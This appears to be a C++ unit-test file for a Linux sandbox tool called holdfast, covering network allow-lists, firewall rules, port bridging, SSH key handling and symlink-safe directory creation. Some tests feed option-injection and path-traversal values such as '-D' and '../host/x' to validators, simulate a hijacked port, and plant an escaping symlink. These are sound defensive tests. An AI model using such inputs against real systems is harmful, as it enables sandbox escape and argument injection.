        Profile wrong = parse_profile("[profile]\nname=t\ncommand=sh\nos=alpine-x\n[bin]\nallow = sh\n[libs]\nuse = shell\n", "t");
        THROWS(ProfileError, resolve_profile_data(wrong, {r.d}));                          // a bundle os is not a host os
        Profile detect = parse_profile(head + "[libs]\nuse = shell\n", "t");              // no os pin and nothing matches this host
        detect.os.clear();
        THROWS(ProfileError, resolve_profile_data(detect, {r.d + "/nonexistent"}));
    });

    test("data files: clipboard = image brings the clip-image lib (sh cat date sleep) by itself", [] {
        DataRoot r;
        write_file(r.d + "/lib/coreutils.profile", "[lib]\ncommands = cat date sleep\n", 0644);
        write_file(r.d + "/lib/clip-image.profile", "[lib]\ncommands = sh cat date sleep\nneeds = shell coreutils\n", 0644);
        write_file(r.d + "/os/fakeos-1.profile",
                   "[os]\nkind = host\nid = fakeos\nversion = 1\n"
                   "[files." + host_arch() + ".base]\nbind = /usr/lib/libc.so.6\n"
                   "[files." + host_arch() + ".shell]\nbind = /usr/lib/libtinfo.so.6\n"
                   "[files." + host_arch() + ".coreutils]\nbind = /usr/lib/libacl.so.1\n"
                   "[files." + host_arch() + ".clip-image]\nbind = /usr/lib/libacl.so.1\n", 0644);
        const std::string head = "[profile]\nname=t\ncommand=sh\nos=fakeos-1\n[bin]\nallow = sh\n";
        Profile img = parse_profile(head + "[libs]\nuse = shell\n[clipboard]\nmode = image\n", "t");
        resolve_profile_data(img, {r.d});
        CHECK(std::find(img.bins.begin(), img.bins.end(), "date") != img.bins.end() && img.bins.size() == 4);   // sh kept once
        CHECK(std::find(img.lib_binds.begin(), img.lib_binds.end(), "/usr/lib/libacl.so.1") != img.lib_binds.end());
        Profile txt = parse_profile(head + "[libs]\nuse = shell\n[clipboard]\nmode = text\n", "t");
        resolve_profile_data(txt, {r.d});
        CHECK(txt.bins == Strings{"sh"} && txt.clipboard_out && !txt.clipboard_image);   // text needs nothing inside
        Profile none = parse_profile(head + "[libs]\nuse = shell\n", "t");
        resolve_profile_data(none, {r.d});
        CHECK(none.bins == Strings{"sh"});
        write_file(r.d + "/os/fakeos-1.profile", "[os]\nkind = host\nid = fakeos\nversion = 1\n[files." + host_arch() + ".base]\nbind = /usr/lib/libc.so.6\n[files." + host_arch() + ".shell]\nbind = /usr/lib/libtinfo.so.6\n[files." + host_arch() + ".coreutils]\nbind = /usr/lib/libacl.so.1\n", 0644);   // no clip-image section: fail closed
        Profile unlocked = parse_profile(head + "[libs]\nuse = shell\n[clipboard]\nmode = image\n", "t");
        THROWS(ProfileError, resolve_profile_data(unlocked, {r.d}));
    });

    test("bridge: expose live state, guarded forwarding, fail closed, clean up", [] {
        char tmpl[] = "/tmp/hf-bridge-XXXXXX";
        CHECK(::mkdtemp(tmpl) != nullptr);
        const std::string d = tmpl;
        const char* old_home = std::getenv("HOLDFAST_HOME");
        const char* old_profiles = std::getenv("HOLDFAST_PROFILES");
        const std::string keep_home = old_home ? old_home : "";
        const std::string keep_profiles = old_profiles ? old_profiles : "";
        const bool had_home = old_home != nullptr, had_profiles = old_profiles != nullptr;
        setenv("HOLDFAST_HOME", (d + "/data").c_str(), 1);
        setenv("HOLDFAST_PROFILES", (d + "/profiles").c_str(), 1);
        User u = fake_user(); u.home = d + "/home"; u.runtime_dir = d + "/run";
        fs::create_directories(u.home);
        fs::create_directories(d + "/profiles");
        write_file(d + "/profiles/target.profile",
                   "[profile]\nname=target\ncommand=sh\n[network]\nmode=pasta\nexpose = 8090 8080\n", 0644);
        Profile tp = load_profile_file(d + "/profiles/target.profile");
        Paths paths = make_paths(u, tp.name, "", "default");
        Profile src = parse_profile("[profile]\nname=src\ncommand=sh\n[network]\nmode=pasta\n", "src");
        int target_host_port = 0;
        std::unique_ptr<BridgeGuards> guards;
        {
            BridgeExpose ex(paths, tp, ::getuid());
            CHECK(ex.mappings().size() == 2 && ex.mappings()[0].second == 8090 && ex.mappings()[1].second == 8080);
            CHECK(ex.mappings()[0].first != ex.mappings()[0].second && ex.mappings()[0].first != ex.mappings()[1].first);
            target_host_port = ex.mappings()[0].first;
            // Stand in for pasta's target-side listeners; the state is published only once both are listening.
            const int l0 = bind_test_listener(ex.mappings()[0].first);
            const int l1 = bind_test_listener(ex.mappings()[1].first);
            CHECK(l0 >= 0 && l1 >= 0);
            bool published = false;
            for (int i = 0; i < 200 && !published; ++i) {
                published = fs::exists(bridge_live_path(paths));
                if (!published) std::this_thread::sleep_for(std::chrono::milliseconds(10));
            }
            CHECK(published);
            bool second_refused = false;
            try { BridgeExpose dup(paths, tp, ::getuid()); } catch (const Error&) { second_refused = true; }
            CHECK(second_refused);                                                    // one live expose owner per instance
            guards = std::make_unique<BridgeGuards>(Strings{"target:8090"}, u, src);
            const auto& m = guards->mappings();
            CHECK(m.size() == 1 && m[0].first == 8090 && m[0].second != target_host_port);
            THROWS(Error, BridgeGuards({"target:9999"}, u, src));                      // not exposed -> fail closed
            Profile conflict = parse_profile("[profile]\nname=src\ncommand=sh\n[network]\nmode=pasta\nconnect_ports=8090\n", "src");
            THROWS(Error, BridgeGuards({"target:8090"}, u, conflict));                 // source port conflict
            THROWS(Error, BridgeGuards({"target:8090", "target:8090"}, u, src));       // duplicate bridge local port
            std::atomic<bool> echoed{false};
            std::thread echo([l0, &echoed] {
                pollfd pf{l0, POLLIN, 0};
                if (::poll(&pf, 1, 2000) > 0) {
                    const int c = ::accept(l0, nullptr, nullptr);
                    if (c >= 0) {
                        char buf[64];
                        const ssize_t n = ::recv(c, buf, sizeof buf, 0);
                        if (n == 4 && std::string(buf, 4) == "ping") {
                            (void)::send(c, "pong", 4, MSG_NOSIGNAL);
                            echoed.store(true);
                        }
                        ::close(c);
                    }
                }
            });
            const int cfd = connect_test_loopback(m[0].second);
            CHECK(cfd >= 0);
            if (cfd >= 0) {
                CHECK(::send(cfd, "ping", 4, MSG_NOSIGNAL) == 4);
                CHECK(recv_some(cfd) == "pong");
                ::close(cfd);
            }
            echo.join();
            CHECK(echoed.load());
            ::close(l0);
            ::close(l1);
        }
        CHECK(!fs::exists(bridge_live_path(paths)));                                   // RAII removed it
        CHECK(fs::exists(paths.state / "bridge.lock"));                                // persistent owner lock stays
        CHECK(guards != nullptr);                                                      // source guard outlives target
        // Rebind the old target port to an unrelated service. The still-running source guard must reject instead of
        // forwarding to the reused port (its own host listener stays bound for the whole source run).
        const int evil = bind_test_listener(target_host_port);
        CHECK(evil >= 0);
        std::atomic<bool> evil_accepted{false};
        std::thread evil_th([evil, &evil_accepted] {
            pollfd pf{evil, POLLIN, 0};
            if (evil > 0 && ::poll(&pf, 1, 1500) > 0) {
                const int c = ::accept(evil, nullptr, nullptr);
                if (c >= 0) {
                    evil_accepted.store(true);
                    (void)::send(c, "evil", 4, MSG_NOSIGNAL);
                    ::close(c);
                }
            }
        });
        const int guarded_port = guards->mappings()[0].second;
        const int cfd = connect_test_loopback(guarded_port);
        if (cfd >= 0) {
            CHECK(recv_some(cfd).empty());                                              // closed, never "evil"
            ::close(cfd);
        }
        evil_th.join();
        CHECK(!evil_accepted.load());
        if (evil >= 0) ::close(evil);
        guards.reset();
        CHECK(connect_test_loopback(guarded_port) < 0);                                 // guard listener gone too
        THROWS(Error, BridgeGuards({"target:8090"}, u, src));                          // target gone
        // A stale file without the live owner lock must never grant access.
        write_file(bridge_live_path(paths),
                   "holdfast-bridge-v2\nprofile=target\ninstance=default\npid=1\ngeneration=0123456789abcdef\n"
                   "port=8090 12345 1\n", 0600);
        THROWS(Error, BridgeGuards({"target:8090"}, u, src));
        if (had_home) setenv("HOLDFAST_HOME", keep_home.c_str(), 1); else unsetenv("HOLDFAST_HOME");
        if (had_profiles) setenv("HOLDFAST_PROFILES", keep_profiles.c_str(), 1); else unsetenv("HOLDFAST_PROFILES");
        std::error_code ec;
        fs::remove_all(d, ec);
    });

    test("net allow: profile keys and --allow", [] {
        const std::string head = "[profile]\nname=t\ncommand=sh\n[network]\n";
        Profile d = parse_profile(head + "mode=pasta\n", "t");
        CHECK(d.net_allow.empty() && (d.net_ports == std::vector<int>{443}));             // default: no list, no LAN
        CHECK(!d.net_lan && parse_profile(head + "mode=pasta\nlan = true\n", "t").net_lan);
        Profile p = parse_profile(head + "mode=pasta\nallow = GitHub.com codeberg.org\nallow = gitlab.com\nports = 443 22\n", "t");
        CHECK((p.net_allow == Strings{"github.com", "codeberg.org", "gitlab.com"}) && (p.net_ports == std::vector<int>{443, 22}));
        CHECK(parse_profile(head + "mode=pasta\n", "t").net_connect_ports.empty());
        Profile hp = parse_profile(head + "mode=pasta\nconnect_ports = 55432 5432:R\nconnect_ports = 6379:r\n", "t");
        CHECK((hp.net_connect_ports == std::vector<int>{55432, 5432, 6379}) && hp.net_allow.empty() && !hp.net_lan);
        CHECK(parse_profile(head + "mode=pasta\n", "t").net_internet);
        Profile off = parse_profile(head + "mode=pasta\ninternet = no\nconnect_ports = 55432\n", "t");
        CHECK(!off.net_internet && off.net_connect_ports == std::vector<int>{55432});
        Profile pub = parse_profile(head + "mode=pasta\ninternet = no\npublish = 8090 8090 8080\n", "t");
        CHECK((pub.net_publish_ports == std::vector<int>{8090, 8080}) && pub.net_connect_ports.empty());
        Profile ex = parse_profile(head + "mode=pasta\ninternet = no\nexpose = 8090 8090 8080\n", "t");
        CHECK((ex.net_expose_ports == std::vector<int>{8090, 8080}) && ex.net_publish_ports.empty());
        Profile pubex = parse_profile(head + "mode=pasta\npublish=8090\nexpose=8090\n", "t");
        CHECK((pubex.net_publish_ports == std::vector<int>{8090}) && (pubex.net_expose_ports == std::vector<int>{8090}));
        for (const char* bad : {"allow=*.github.com", "allow=10.0.0.1", "allow=github.com:22", "allow=localhost", "allow=any", "lan=maybe", "allow=github.com\nlan=yes", "ports=22",
                                "ports=0", "ports=65536", "ports=https", "ports=", "connect_ports=", "connect_ports=0", "connect_ports=65536",
                                "connect_ports=postgres", "connect_ports=:R", "connect_ports=55432:", "connect_ports=55432:W",
                                "connect_ports=55432:RW", "connect_ports=55432:x", "connect_ports=55432:R:R",
                                "publish=", "publish=0", "publish=65536", "publish=8080:8080", "publish=127.0.0.1:8080",
                                "expose=", "expose=0", "expose=65536", "expose=8080:8080", "expose=127.0.0.1:8080",
                                "connect_ports=8090\npublish=8090", "connect_ports=8090\nexpose=8090",
                                "internet=maybe", "internet=no\nlan=yes", "internet=no\nallow=github.com"})
            THROWS(ProfileError, parse_profile(head + "mode=pasta\n" + bad + "\n", "t"));
        THROWS(ProfileError, parse_profile(head + "mode=host\nallow=github.com\n", "t"));
        THROWS(ProfileError, parse_profile(head + "mode=host\nconnect_ports=55432\n", "t"));
        THROWS(ProfileError, parse_profile(head + "mode=host\ninternet=no\n", "t"));
        THROWS(ProfileError, parse_profile(head + "mode=host\npublish=8090\n", "t"));
        THROWS(ProfileError, parse_profile(head + "mode=host\nexpose=8090\n", "t"));
        THROWS(ProfileError, parse_profile(head + "mode=wireguard\nconnect_ports=55432\nwg_conf=/x\n", "t"));
        THROWS(ProfileError, parse_profile(head + "mode=wireguard\ninternet=no\nwg_conf=/x\n", "t"));
        THROWS(ProfileError, parse_profile(head + "mode=wireguard\npublish=8090\nwg_conf=/x\n", "t"));
        THROWS(ProfileError, parse_profile(head + "mode=wireguard\nexpose=8090\nwg_conf=/x\n", "t"));
        CHECK((*parse_args("run", {"--allow=github.com,gitlab.com", "p"}).run.allow == Strings{"github.com", "gitlab.com"}));
        THROWS(Error, parse_args("run", {"--allow=", "p"}));
        THROWS(Error, parse_args("run", {"--allow=any", "p"}));
        CHECK(parse_args("run", {"--lan", "p"}).run.lan && !parse_args("run", {"p"}).run.lan);
        p.net_lan = true;
        p.net_internet = false;
        p.net_connect_ports = {55432};
        p.net_publish_ports = {8090};
        p.net_expose_ports = {8080};
        Recipe dep = parse_recipe("[recipe]\nos = alpine-x\nshared = no\n[network]\nmode = pasta\n[build]\nrun = a\n", "t", "x");
        CHECK(local_recipe_profile(p, dep).net_allow.empty() && !local_recipe_profile(p, dep).net_lan && local_recipe_profile(p, dep).net_internet &&
              local_recipe_profile(p, dep).net_connect_ports.empty() && local_recipe_profile(p, dep).net_publish_ports.empty() &&
              local_recipe_profile(p, dep).net_expose_ports.empty());   // install steps: internet, no LAN/host loopback/publish/expose
        dep.net = NetMode::None;
        CHECK(local_recipe_profile(p, dep).net_allow.empty());
        if (fs::is_directory("data/profile")) {
            const Strings forges = {"github.com", "codeberg.org", "gitlab.com", "git.sr.ht"};
            for (const char* n : {"lazygit", "lazygit-dev"})
                CHECK(parse_profile(read_file(std::string("data/profile/") + n + ".profile"), n).net_allow == forges);
        }
    });

    test("net allow: IPv6 is dropped when the host has no route", [] {
        const std::map<std::string, Strings> m = {{"git.sr.ht", {"2a03:6000:1813:1337::155", "46.23.81.155"}}};
        const auto v4 = without_ipv6(m);
        CHECK(v4.at("git.sr.ht") == Strings{"46.23.81.155"});
        CHECK(pinned_hosts(v4) == "46.23.81.155 git.sr.ht\n");
        THROWS(Error, without_ipv6({{"v6only.example.org", {"2606:4700:90:0:f22e:fbec:5bed:a9b9"}}}));
    });

    test("net allow: addresses, cache and ruleset", [] {
        for (const char* a : {"140.82.121.3", "172.65.251.78", "2606:4700:90:0:f22e:fbec:5bed:a9b9"}) CHECK(is_public_address(a));
        for (const char* a : {"0.0.0.0", "10.1.2.3", "100.64.0.1", "127.0.0.1", "169.254.1.1", "172.16.0.1", "192.0.2.53", "192.168.1.1",
                              "224.0.0.1", "255.255.255.255", "::1", "fe80::1", "fd00::1", "::ffff:10.0.0.1", "64:ff9b::a00:1",
                              "2002:a00:1::1", "2001:db8::1", "github.com", ""})
            CHECK(!is_public_address(a));

        char tmpl[] = "/tmp/hf-allow-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        const fs::path cache = d + "/cache/pasta-iplist.toml";
        int calls = 0;
        const Resolver ok = [&](const std::string&) { ++calls; return Strings{"140.82.121.3", "192.168.1.1", "140.82.121.3"}; };
        const Resolver down = [](const std::string&) { return Strings{}; };
        auto r = resolve_allow({"github.com"}, cache, 1000, false, ok);
        CHECK((r["github.com"] == Strings{"140.82.121.3"}) && calls == 1);                 // LAN answer dropped, duplicates merged
        CHECK(resolve_allow({"github.com"}, cache, 1000 + kIpListTtl - 1, false, down) == r);   // fresh: no lookup
        THROWS(Error, resolve_allow({"github.com"}, cache, 1000 + kIpListTtl, false, down));    // stale is never reused
        resolve_allow({"github.com"}, cache, 1001, true, ok);
        CHECK(calls == 2);                                                                 // forced
        resolve_allow({"github.com"}, cache, 500, false, ok);
        CHECK(calls == 3);                                                                 // clock moved back
        THROWS(Error, resolve_allow({"lan.example.com"}, cache, 1000, false, [](const std::string&) { return Strings{"10.0.0.1"}; }));

        IpList l = parse_ip_list("[\"github.com\"]\nresolved = 1\nexpires = 2\naddresses = [\"10.0.0.1\", \"140.82.121.3\"]\njunk\n");
        CHECK((l["github.com"].addresses == Strings{"140.82.121.3"}) && l["github.com"].expires == 2);   // edited cache cannot open the LAN
        CHECK(parse_ip_list(render_ip_list(l))["github.com"].addresses == l["github.com"].addresses);

        CHECK(network_prefix("192.168.1.7", "255.255.255.0") == "192.168.1.0/24");
        CHECK(network_prefix("2a02:1234:5:6::9", "ffff:ffff:ffff:ffff::") == "2a02:1234:5:6::/64");
        CHECK(network_prefix("10.0.0.1", "0.0.0.0").empty() && network_prefix("x", "y").empty());
        const std::string open = nft_lan_block({"2a02:1234:5:6::/64"});
        CHECK(open.find("policy accept") != std::string::npos);
        for (const char* rule : {"ip daddr 192.168.0.0/16 reject", "ip daddr 10.0.0.0/8 reject", "ip6 daddr fe80::/10 reject", "ip6 daddr 2a02:1234:5:6::/64 reject"})
            CHECK(open.find(rule) != std::string::npos);
        CHECK(open.find("udp dport 53 accept") < open.find("reject"));                    // DNS first: its address is in a reserved range
        const std::string none = nft_ruleset({}, {443});
        CHECK(none.find("policy drop") != std::string::npos && none.find("daddr") == std::string::npos);
        const std::string rules = nft_ruleset({{"a.example.com", {"140.82.121.3", "2606:4700::1"}}}, {443, 22});
        CHECK(rules.find("ip daddr { 140.82.121.3 } tcp dport { 443, 22 } accept") != std::string::npos);
        CHECK(rules.find("ip6 daddr { 2606:4700::1 } tcp dport { 443, 22 } accept") != std::string::npos);
        CHECK(pinned_hosts(r) == "140.82.121.3 github.com\n");

        ArgBuilder b;
        b.command({"true"});
        const Strings v = launcher_argv("/usr/bin/bwrap", d, b, "", "/usr/bin/nft", d + "/net.nft");
        CHECK(has_seq(v, {"/usr/bin/bwrap", "/usr/bin/nft", d + "/net.nft", "true"}));
        CHECK(v[2].find("-f \"$r\" ||") < v[2].find("exec \"$b\""));                       // filter first, or no sandbox
        fs::remove_all(d);
    });

    test("ssh key: one named key from HOLDFAST_SSH_KEYS, never mounted", [] {
        char tmpl[] = "/tmp/hf-ssh-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d; u.runtime_dir = d + "/run";
        fs::create_directories(d + "/proj/keys");
        write_file(d + "/proj/keys/work", "k", 0600);
        fs::create_symlink(d + "/proj/keys/work", d + "/proj/keys/link");
        unsetenv("HOLDFAST_SSH_KEYS");
        THROWS(Error, ssh::find_key("work", d));                                          // asked for, but no directory
        setenv("HOLDFAST_SSH_KEYS", "~/proj/keys", 1);
        CHECK(ssh::find_key("work", d) == fs::path(d + "/proj/keys/work"));
        for (const char* bad : {"missing", "link", "../keys/work", "keys/work", "/nonexistent/key", ".hidden", "work.pub", "-D", ""})
            THROWS(Error, ssh::find_key(bad, d));
        Policy pol(u, {});
        THROWS(PolicyError, pol.check_bind(d + "/proj/keys/work", false));
        THROWS(PolicyError, pol.check_cwd(d + "/proj"));                                  // a tree that contains the keys
        setenv("HOLDFAST_SSH_KEYS", "relative/dir", 1);
        THROWS(Error, ssh::find_key("work", d));
        unsetenv("HOLDFAST_SSH_KEYS");
#ifndef HOLDFAST_PARANOID_SSH
        // an absolute or ~/ path needs no HOLDFAST_SSH_KEYS
        CHECK(ssh::find_key(d + "/proj/keys/work", d) == fs::path(d + "/proj/keys/work"));
        CHECK(ssh::find_key("~/proj/keys/work", d) == fs::path(d + "/proj/keys/work"));
        THROWS(Error, ssh::find_key("work", d));
#endif
#ifdef HOLDFAST_PARANOID_SSH
        setenv("HOLDFAST_SSH_KEYS", "~/proj/keys", 1);
        CHECK(ssh::find_key("work", d) == fs::path(d + "/proj/keys/work"));
        for (const char* bad : {d.c_str(), "~/proj/keys/work", "../keys/work", "keys/work"})
            THROWS(Error, ssh::find_key(bad, d));
        THROWS(Error, ssh::find_key((d + "/proj/keys/work"), d));              // absolute: refused even inside the dir
        unsetenv("HOLDFAST_SSH_KEYS");
#endif
        const auto rules = parse_ssh_rules("# c\n~/code/ = personal\n\n" + d + "/code/work = work\n~/code/work/acme/ = ~/proj/keys/work\n", d, "r");
        CHECK(rules.size() == 3);
        CHECK(match_ssh_rule(rules, d + "/code/x")->key == "personal");
        CHECK(match_ssh_rule(rules, d + "/code/work/repo")->key == "work");               // deepest folder wins
        CHECK(match_ssh_rule(rules, d + "/code/work/acme")->key == "~/proj/keys/work");
        CHECK(match_ssh_rule(rules, d + "/code/workshop")->key == "personal");            // folders, not string prefixes
        CHECK(!match_ssh_rule(rules, d + "/other"));
        for (const char* bad : {"~/code", "code = work", "~/code =", "~/a = x\n~/a/ = y"}) THROWS(Error, parse_ssh_rules(bad, d, "r"));
        CHECK(load_ssh_rules(d).empty());                                                 // no file, no rules
        fs::create_directories(d + "/.config/holdfast");
        write_file(ssh_rules_file(d), "~/code/ = ~/proj/keys/work\n", 0600);
        THROWS(PolicyError, Policy(u, {}).check_cwd(d + "/proj"));                        // a key named by a rule is never mounted
        CHECK(parse_args("run", {"--no-ssh-key", "p"}).run.no_ssh_key);
        // trusted hosts: required, only the listed ones, saved only on a yes
        const fs::path trust = d + "/cfg/known_hosts", mine = d + "/my_known_hosts";
        int scans = 0, asked = 0;
        bool answer = false;
        ssh::HostSources src;
        src.lookup = [](const std::string& h, const fs::path& f) {
            std::istringstream in(read_file(f));
            std::string line, out = "# found\n";
            while (std::getline(in, line)) if (line.rfind(h + " ", 0) == 0) out += line + "\n";
            return out;
        };
        src.scan = [&](const std::string& h) { ++scans; return h == "down.example.com" ? std::string() : h + " ssh-ed25519 NET\n"; };
        src.fingerprint = [](const std::string&) { return std::string("SHA256:x\n"); };
        write_file(mine, "github.com ssh-ed25519 MINE\n", 0600);
        THROWS(Error, ssh::trusted_hosts({"github.com"}, trust, mine, src));              // no terminal: nothing is added
        src.ask = [&](const std::string&) { ++asked; return answer; };
        THROWS(Error, ssh::trusted_hosts({"github.com"}, trust, mine, src));              // declined
        CHECK(!fs::exists(trust) && asked == 1 && scans == 0);                            // your own entry: no network fetch
        answer = true;
        const ssh::Trusted t = ssh::trusted_hosts({"github.com", "down.example.com", "gitlab.com"}, trust, mine, src);
        CHECK((t.hosts == Strings{"github.com", "gitlab.com"}) && scans == 2 && asked == 3);
        CHECK(t.lines == "github.com ssh-ed25519 MINE\ngitlab.com ssh-ed25519 NET\n" && read_file(trust) == t.lines);
        src.ask = nullptr;
        CHECK((ssh::trusted_hosts({"gitlab.com"}, trust, mine, src).lines == "gitlab.com ssh-ed25519 NET\n"));
        THROWS(Error, ssh::trusted_hosts({}, trust, mine, src));                          // never an unrestricted key
        CHECK(has_seq(ssh::add_argv("/s", "/k", "/h", {"a.example.com", "b.example.com"}),
                      {"-H", "/h", "-h", "a.example.com", "-h", "b.example.com", "--", "/k"}));
        CHECK((parse_profile("[ssh]\nhosts = GitHub.com\n", "t").ssh_hosts == Strings{"github.com"}));
        THROWS(ProfileError, parse_profile("[ssh]\nhosts = -x\n", "t"));
        CHECK(has_seq(ssh::agent_argv("/s"), {"-P", "/nonexistent/*"}));                  // the host agent loads no libraries
        CHECK(parse_args("run", {"--ssh-key=work", "p"}).run.ssh_key == std::string("work"));
        THROWS(Error, parse_args("run", {"--ssh-key=", "p"}));
#ifndef HOLDFAST_PARANOID_SSH
        CHECK(parse_args("run", {"--ssh-key=../keys/k", "p"}).run.ssh_key ==
              (fs::current_path().parent_path() / "keys/k").string());                      // relative path: resolved against cwd
        CHECK(parse_args("run", {"--ssh-key=~/k", "p"}).run.ssh_key == std::string("~/k"));
#endif
        CHECK(!parse_profile("[profile]\nname=t\n", "t").ssh_allow_key);                  // opt-in per profile
        CHECK(parse_profile("[ssh]\nallow_key = yes\n", "t").ssh_allow_key);
        THROWS(ProfileError, parse_profile("[ssh]\nkey = work\n", "t"));
        if (fs::is_directory("data/profile")) CHECK(parse_profile(read_file("data/profile/lazygit.profile"), "lazygit").ssh_allow_key);
        fs::remove_all(d);
    });

    test("bridge: publishes for a listener whose /proc entry is unreadable, and only for the right user", [] {
        char tmpl[] = "/tmp/hf-bridge2-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home"; u.runtime_dir = d + "/run";
        fs::create_directories(u.home);
        Profile p = parse_profile("[profile]\nname=quiet\ncommand=sh\n[network]\nmode=pasta\nexpose = 8090\n", "t");
        Paths paths = make_paths(u, p.name, "", "default");
        paths.state = d + "/state";
        fs::create_directories(paths.state);
        const auto publishes = [&](uid_t uid, int tries) {
            BridgeExpose ex(paths, p, uid);
            int ready[2];
            CHECK(::pipe(ready) == 0);
            const pid_t child = ::fork();
            if (child == 0) {                                                         // as pasta: bind, then go non-dumpable
                (void)::prctl(PR_SET_DUMPABLE, 0);
                const int fd = bind_test_listener(ex.mappings()[0].first);
                if (fd < 0 || ::write(ready[1], "y", 1) != 1) ::_exit(1);
                for (;;) ::pause();
            }
            ::close(ready[1]);                                                        // a failed child reads as EOF
            char ok = 'n';
            CHECK(::read(ready[0], &ok, 1) == 1 && ok == 'y');
            bool published = false;
            for (int i = 0; i < tries && !published; ++i) {
                std::this_thread::sleep_for(std::chrono::milliseconds(10));
                published = fs::exists(bridge_live_path(paths));
            }
            ::kill(child, SIGKILL);
            ::waitpid(child, nullptr, 0);
            ::close(ready[0]);
            return published;
        };
        CHECK(publishes(::getuid(), 300));
        CHECK(!publishes(::getuid() + 1, 50));                                        // another user's listener: never
        fs::remove_all(d);
    });

    test("sys: directories in the sandbox's home are never made through a symlink", [] {
        char tmpl[] = "/tmp/hf-beneath-XXXXXX";
        const fs::path d = mkdtemp(tmpl);
        const fs::path home = d / "home", host = d / "host";
        fs::create_directories(home);
        fs::create_directories(host);
        fs::permissions(host, fs::perms(0755));
        make_private_dir_beneath(home, ".local/share/app");
        CHECK(fs::is_directory(home / ".local/share/app"));
        CHECK((fs::status(home / ".local/share/app").permissions() & fs::perms::mask) == fs::perms(0700));
        make_private_dir_beneath(home, ".local/share/app");                           // again: fine
        fs::create_directory_symlink(host, home / ".config");                         // what a sandboxed program could leave
        THROWS(Error, make_private_dir_beneath(home, ".config"));
        THROWS(Error, make_private_dir_beneath(home, ".config/app"));
        CHECK(fs::is_empty(host) && (fs::status(host).permissions() & fs::perms::mask) == fs::perms(0755));
        write_file(home / "file", "x");
        THROWS(Error, make_private_dir_beneath(home, "file/x"));
        THROWS(Error, make_private_dir_beneath(home, "../host/x"));
        THROWS(Error, make_private_dir_beneath(home, "/etc"));
        refuse_symlinks_beneath(home, ".local/share/app/not/there/yet");
        THROWS(Error, refuse_symlinks_beneath(home, ".config/app"));
        THROWS(Error, refuse_symlinks_beneath(home, "a/../../host"));
        fs::remove_all(d);
    });

    test("profile: --net, --lan and --allow cannot lift a limit the profile sets", [] {
        const std::string head = "[profile]\nname=t\ncommand=sh\n[network]\nmode=pasta\n";
        Profile sealed = parse_profile(head + "internet = no\n", "t");
        check_network_rules(sealed, "t");
        Profile lan = sealed; lan.net_lan = true;
        THROWS(ProfileError, check_network_rules(lan, "t"));
        Profile allow = sealed; allow.net_allow = {"github.com"};
        THROWS(ProfileError, check_network_rules(allow, "t"));
        for (const char* limit : {"internet = no\n", "allow = github.com\n", "connect_ports = 55432\n"})
            for (NetMode m : {NetMode::Host, NetMode::Wireguard}) {
                Profile p = parse_profile(head + limit, "t");
                p.net = m;
                THROWS(ProfileError, check_network_rules(p, "t"));
                p.net = NetMode::None;
                check_network_rules(p, "t");                                          // stricter is always fine
            }
    });

    test("gpu: only cards driven by amdgpu count", [] {
        char tmpl[] = "/tmp/hf-gpusys-XXXXXX";
        const fs::path sys = mkdtemp(tmpl);
        const auto card = [&](const std::string& render, const std::string& driver) {
            fs::create_directories(sys / "class/drm" / render / "device");
            if (!driver.empty()) fs::create_symlink("../../../bus/pci/drivers/" + driver, sys / "class/drm" / render / "device/driver");
        };
        card("renderD128", "i915"); card("renderD129", "amdgpu"); card("renderD130", "nvidia"); card("renderD131", "");
        CHECK(amdgpu_drives("renderD129", sys));
        for (const char* other : {"renderD128", "renderD130", "renderD131", "renderD132"}) CHECK(!amdgpu_drives(other, sys));
        fs::remove_all(sys);
        const std::string head = "[profile]\nname=t\ncommand=sh\n";
        CHECK(parse_profile(head + "[gpu]\nmode = amdgpu\nrequire_compaction_off = yes\n", "t").gpu_require_compaction_off);
        CHECK(!parse_profile(head + "[gpu]\nmode = amdgpu\n", "t").gpu_require_compaction_off);
        THROWS(ProfileError, parse_profile(head + "[gpu]\nrequire_compaction_off = yes\n", "t"));
        for (const char* n : {"strata-qwen4", "pyroclast-mistral5", "pyroclast-qwen4"})
            if (fs::is_directory("data/profile"))
                CHECK(parse_profile(read_file(std::string("data/profile/") + n + ".profile"), n).gpu_require_compaction_off);
    });

    test("cli: option forms, and mistakes that are named", [] {
        const auto says = [](const std::string& cmd, const Strings& rest, const std::string& want) {
            try { check_positionals(parse_args(cmd, rest)); } catch (const UsageError& e) { return std::string(e.what()).find(want) != std::string::npos; }
            return false;
        };
        Cli c = parse_args("run", {"p", "--net", "pasta", "--cwd", "/x", "-yv"});     // a value may be the next word
        CHECK(c.run.net == NetMode::Pasta && c.run.cwd == fs::path("/x") && c.run.yes && c.verbose && (c.pos == Strings{"p"}));
        CHECK(says("run", {"--cwd", "-y", "p"}, "expects a value"));                  // not a directory called -y
        CHECK(says("run", {"p", "--ne=pasta"}, "did you mean --net"));
        CHECK(says("run", {"p", "--net=pata"}, "did you mean pasta"));
        CHECK(says("run", {"p", "--yes=no"}, "takes no value"));
        CHECK(says("run", {"p", "-yx"}, "unknown option -x"));
        CHECK(says("list", {"--net=host"}, "does not apply to `list`"));              // ignored silently before
        CHECK(says("run", {"p", "ls", "-v"}, "holdfast run p -- ls"));
        CHECK(says("run", {"p", "ls", "-la"}, "holdfast run p -- ls"));
        CHECK(says("run", {}, "PROFILE"));
        CHECK(says("doctor", {"x"}, "unexpected 'x'"));
        CHECK(says("path", {"p", "--", "ls"}, "takes no command"));
        CHECK(!handle_meta({"run", "p", "--", "--help"}));                            // the sandboxed program's own --help
        CHECK(closest("opncode", {"claude", "opencode"}) == std::string("opencode") && !closest("zzz", {"claude", "opencode"}));
    });

    test("cli: every command and option is complete: help, man page, completion", [] {
        User u = fake_user();
        const auto has = [&](const Strings& words, const std::string& want) {
            for (const auto& c : complete(words, u).candidates) if (c.text == want) return true;
            return false;
        };
        std::string man;
        if (fs::exists("man/holdfast.1")) {
            for (char ch : read_file("man/holdfast.1")) if (ch != '\\') man += ch;
            man += '\n';
        }
        std::set<std::string> letters;
        for (const auto& o : option_specs()) {
            CHECK(*o.help && *o.group);
            if (o.letter) CHECK(letters.insert(std::string(1, o.letter)).second && o.takes == Takes::Nothing);   // parse_args relies on it
            for (const auto& cmd : split_ws(std::strcmp(o.commands, "*") == 0 ? "run" : o.commands)) {
                CHECK(find_command(cmd) != nullptr);
                CHECK(has({cmd, o.name}, o.takes == Takes::Value ? std::string(o.name) + "=" : o.name));
            }
